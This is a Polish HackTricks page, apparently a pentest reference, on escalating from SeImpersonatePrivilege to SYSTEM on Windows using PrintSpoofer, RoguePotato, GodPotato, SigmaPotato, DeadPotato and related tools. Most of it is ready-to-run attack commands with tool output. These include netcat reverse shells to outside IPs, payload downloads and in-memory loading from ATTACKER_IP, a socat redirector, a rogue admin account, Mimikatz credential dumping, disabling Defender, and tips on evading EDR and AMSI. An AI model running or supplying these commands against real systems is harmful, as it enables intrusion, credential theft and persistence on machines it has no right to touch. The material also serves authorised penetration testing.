# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato nie działa** w systemach Windows Server 2019 i Windows 10 w wersji 1809 lub nowszej. Jednak [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) umożliwia **wykorzystanie tych samych uprawnień i uzyskanie dostępu na poziomie `NT AUTHORITY\SYSTEM`** . Ten [wpis na blogu](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/) szczegółowo omawia narzędzie `PrintSpoofer`, którego można użyć do nadużywania uprawnień personifikacji na hostach z systemem Windows 10 i Server 2019, na których JuicyPotato już nie działa.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> Nowoczesną alternatywą, często aktualizowaną w latach 2024–2025, jest SigmaPotato (fork GodPotato), która dodaje obsługę użycia refleksji .NET i działania w pamięci oraz rozszerzoną obsługę systemów operacyjnych. Poniżej znajdziesz szybki przykład użycia, a repozytorium — w sekcji „Źródła”.

Powiązane strony zawierające informacje wprowadzające i techniki ręczne:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>Wymagania i częste pułapki

Wszystkie poniższe techniki polegają na nadużywaniu uprzywilejowanej usługi obsługującej personifikację, z kontekstu, który ma jedno z następujących uprawnień:

- SeImpersonatePrivilege (najczęstsze) lub SeAssignPrimaryTokenPrivilege
- Wysoki poziom integralności nie jest wymagany, jeśli token ma już SeImpersonatePrivilege (co jest typowe dla wielu kont usług, takich jak IIS AppPool, MSSQL itp.)

Szybkie sprawdzenie uprawnień:

```cmd
whoami /priv | findstr /i impersonate
```

Uwagi operacyjne:

- Jeśli powłoka działa z ograniczonym tokenem, któremu brakuje SeImpersonatePrivilege (częste w niektórych kontekstach w przypadku Local Service/Network Service), przywróć domyślne uprawnienia konta za pomocą FullPowers, a następnie uruchom Potato. Przykład: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- Token procesu może mieć mniej uprawnień niż inny token tego samego konta usługi lub sesji logowania. W niektórych konfiguracjach klient nazwanej potoki w tej samej sesji może udostępnić inny token z SeImpersonatePrivilege, ale skonfigurowane dla usługi `RequiredPrivileges` i `whoami /priv` opisują różne kwestie i nie dowodzą, że taki token jest dostępny. Przed rozważeniem ścieżki personifikacji sprawdź rzeczywisty token.
- PrintSpoofer wymaga, aby usługa Print Spooler działała i była dostępna przez lokalny punkt końcowy RPC (spoolss). W utwardzonych środowiskach, w których usługę Spooler wyłączono po PrintNightmare, wybierz raczej RoguePotato/GodPotato/DCOMPotato/EfsPotato.
- RoguePotato wymaga dostępnego przez TCP/135 resolvera OXID. Jeśli ruch wychodzący jest blokowany, użyj przekierowania/forwardera portów (zobacz przykład poniżej). Sprawdź flagi obsługiwane przez używaną kompilację.
- EfsPotato/SharpEfsPotato nadużywają MS-EFSR; jeśli jeden potok jest blokowany, spróbuj innych potoków (lsarpc, efsrpc, samr, lsass, netlogon).
- Błąd 0x6d3 podczas RpcBindingSetAuthInfo zwykle oznacza nieznaną lub nieobsługiwaną usługę uwierzytelniania RPC; spróbuj innego potoku/transportu albo upewnij się, że usługa docelowa działa.
- Forki typu „wszystko w jednym”, takie jak DeadPotato, zawierają dodatkowe moduły ładunków (Mimikatz/SharpHound/wyłączanie Defendera), które zapisują dane na dysku; należy spodziewać się większego prawdopodobieństwa wykrycia przez EDR niż w przypadku lekkich oryginalnych wersji.

## <span class="translation-source-anchor" id="quick-demo"></span>Szybka demonstracja

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Notes:
- Możesz użyć -i, aby uruchomić proces interaktywny w bieżącej konsoli, albo -c, aby wykonać jednowierszowe polecenie.
- Wymagana jest usługa Spooler. Jeśli jest wyłączona, operacja zakończy się niepowodzeniem.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

W [użyciu opisanym w projekcie źródłowym](https://github.com/antonioCoco/RoguePotato#usage) `-e` podaje polecenie, `-l` wybiera port lokalnego resolvera, a opcjonalne `-c` wybiera CLSID. Jeśli aktywacja COM uruchomi usługę, której ścieżka do pliku wykonywalnego została wcześniej zmodyfikowana, usługa może wykonać zmienione polecenie niezależnie od podszywania się pod token; przed przypisaniem zaobserwowanego uruchomienia z uprawnieniami SYSTEM tej technice sprawdź konfigurację usługi.

Jeśli ruch wychodzący na porcie 135 jest blokowany, przekieruj resolver OXID przez socat na hoście przekierowującym:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato to nowsza technika nadużycia COM, opublikowana pod koniec 2022 r., która atakuje usługę **PrintNotify** zamiast Spooler/BITS. Plik binarny tworzy instancję serwera COM PrintNotify, podstawia fałszywy obiekt `IUnknown`, a następnie wywołuje uprzywilejowane wywołanie zwrotne za pomocą `CreatePointerMoniker`. Gdy usługa PrintNotify (działająca jako **SYSTEM**) nawiąże połączenie zwrotne, proces duplikuje otrzymany token i uruchamia dostarczony ładunek z pełnymi uprawnieniami.<sup>[[13]](#references)</sup>

Najważniejsze informacje operacyjne:

* Działa w systemach Windows 10/11 oraz Windows Server 2012–2022, o ile zainstalowana jest usługa Print Workflow/PrintNotify (jest dostępna nawet wtedy, gdy starsza usługa Spooler jest wyłączona po PrintNightmare).
* Kontekst wywołujący musi mieć uprawnienie **SeImpersonatePrivilege** (typowe dla IIS APPPOOL, MSSQL i kont usług zadań zaplanowanych).
* Akceptuje bezpośrednie polecenie lub tryb interaktywny, dzięki któremu można pozostać w pierwotnej konsoli. Przykład:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* Ponieważ rozwiązanie opiera się wyłącznie na COM, nie wymaga nasłuchiwania nazwanych potoków ani zewnętrznych przekierowań, dzięki czemu może zastąpić RoguePotato na hostach, na których Defender blokuje jego wiązanie RPC.

Operatorzy tacy jak Ink Dragon uruchamiają PrintNotifyPotato natychmiast po uzyskaniu RCE przez ViewState w SharePoint, aby przejść od procesu roboczego `w3wp.exe` do SYSTEM przed instalacją ShadowPad.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

Wskazówka: jeśli jeden potok nie działa lub EDR go blokuje, wypróbuj inne obsługiwane potoki:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Notes:
- Działa w systemach Windows 8/8.1–11 oraz Server 2012–2022, gdy dostępne jest SeImpersonatePrivilege.
- Pobierz plik binarny zgodny z zainstalowanym środowiskiem uruchomieniowym (np. `GodPotato-NET4.exe` w nowoczesnym systemie Server 2022).
- Jeśli początkowy mechanizm wykonawczy to webshell/UI z krótkimi limitami czasu, umieść payload w skrypcie i poproś GodPotato o jego uruchomienie zamiast wykonywać długie polecenie w jednej linii.<sup>[[12]](#references)</sup>

Szybki sposób umieszczenia skryptu w zapisywalnym katalogu głównym witryny IIS:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![obraz](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato udostępnia dwa warianty atakujące obiekty DCOM usług, które domyślnie używają RPC_C_IMP_LEVEL_IMPERSONATE. Skompiluj lub użyj dostarczonych plików binarnych i uruchom polecenie:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (zaktualizowany fork GodPotato)

SigmaPotato oferuje nowoczesne udogodnienia, takie jak wykonywanie w pamięci za pomocą refleksji .NET oraz pomocnik do uruchamiania powłoki zwrotnej PowerShell.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

Dodatkowe funkcje w kompilacjach z lat 2024–2025 (v1.2.x):
- Wbudowana flaga powłoki zwrotnej `--revshell` oraz usunięcie limitu 1024 znaków w PowerShellu, dzięki czemu można za jednym razem uruchamiać długie payloady omijające AMSI.
- Składnia przyjazna refleksji (`[SigmaPotato]::Main()`) oraz prymitywna sztuczka unikania AV za pomocą `VirtualAllocExNuma()`, która ma zmylić proste mechanizmy heurystyczne.
- Osobny plik `SigmaPotatoCore.exe`, skompilowany dla .NET 2.0, przeznaczony do środowisk PowerShell Core.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (przeróbka GodPotato z 2024 r. z modułami)

DeadPotato zachowuje łańcuch podszywania się OXID/DCOM z GodPotato, ale zawiera wbudowane narzędzia posteksploatacyjne, dzięki którym operatorzy mogą od razu uzyskać uprawnienia SYSTEM oraz przeprowadzać działania utrwalające dostęp i zbieranie danych bez dodatkowych narzędzi.<sup>[[15]](#references)</sup>

Typowe moduły (wszystkie wymagają SeImpersonatePrivilege):

- `-cmd "<cmd>"` — uruchom dowolne polecenie jako SYSTEM.
- `-rev <ip:port>` — szybka powłoka zwrotna.
- `-newadmin user:pass` — utwórz lokalne konto administratora w celu utrwalenia dostępu.
- `-mimi sam|lsa|all` — zrzuć i uruchom Mimikatz, aby wyłuskać dane uwierzytelniające (zapisuje na dysku i jest łatwy do wykrycia).
- `-sharphound` — uruchom zbieranie danych przez SharpHound jako SYSTEM.
- `-defender off` — wyłącz ochronę w czasie rzeczywistym programu Defender (bardzo łatwe do wykrycia).

Przykładowe polecenia w jednej linii:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

Ponieważ narzędzie zawiera dodatkowe pliki binarne, spodziewaj się większej liczby alertów AV/EDR; gdy liczy się skrytość, użyj lżejszego GodPotato/SigmaPotato.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [PrintSpoofer – nadużywanie uprawnień do podszywania się w systemie Windows 10 i Server 2019](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [Koniec z JuicyPotato? Stara historia, witaj RoguePotato](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – Przywróć domyślne uprawnienia tokenu dla kont usług](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — wyciek NTLM przez WMP → junction NTFS do webroota, RCE → FullPowers + GodPotato do SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — makro LibreOffice → webshell IIS → GodPotato do SYSTEM](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Wewnątrz Ink Dragon: ujawnienie sieci przekaźnikowej i wewnętrznego działania skrytej operacji ofensywnej](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – przeróbka GodPotato z wbudowanymi modułami post-ex](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
